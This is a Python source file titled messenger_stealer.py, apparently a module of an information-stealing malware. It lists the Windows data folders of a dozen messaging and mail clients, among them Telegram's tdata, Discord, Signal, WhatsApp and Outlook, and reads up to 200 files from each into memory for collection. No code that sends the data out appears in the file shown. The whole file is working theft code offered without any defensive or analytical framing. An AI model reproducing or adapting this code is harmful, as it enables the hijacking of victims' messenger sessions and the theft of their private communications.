# messenger_stealer.py
import os, glob
from config import APPDATA, LOCAL

TARGETS = {
    "telegram":  [os.path.join(APPDATA, "Telegram Desktop", "tdata")],
    "discord":   [os.path.join(APPDATA, "discord"), os.path.join(APPDATA, "discordptb")],
    "whatsapp":  [os.path.join(APPDATA, "WhatsApp")],
    "signal":    [os.path.join(APPDATA, "Signal")],
    "viber":     [os.path.join(APPDATA, "Viber")],
    "skype":     [os.path.join(APPDATA, "Skype")],
    "element":   [os.path.join(APPDATA, "Element")],
    "icq":       [os.path.join(APPDATA, "ICQ")],
    "jabber":    [os.path.join(APPDATA, "Jabber")],
    "outlook":   [os.path.join(LOCAL, "Microsoft", "Outlook")],
    "pidgin":    [os.path.join(APPDATA, ".purple")],
    "tox":       [os.path.join(APPDATA, "Tox")],
}

def _walk(path, limit=200):
    files = {}
    if not os.path.exists(path):
        return files
    for root, _, fns in os.walk(path):
        for fn in fns[:limit]:
            fp = os.path.join(root, fn)
            rel = os.path.relpath(fp, path)
            try:
                files[rel] = open(fp, "rb").read()
            except Exception:
                pass
    return files

def collect_messengers():
    out = {}
    for name, paths in TARGETS.items():
        for p in paths:
            if os.path.exists(p):
                out[name] = _walk(p)
                break
    return out
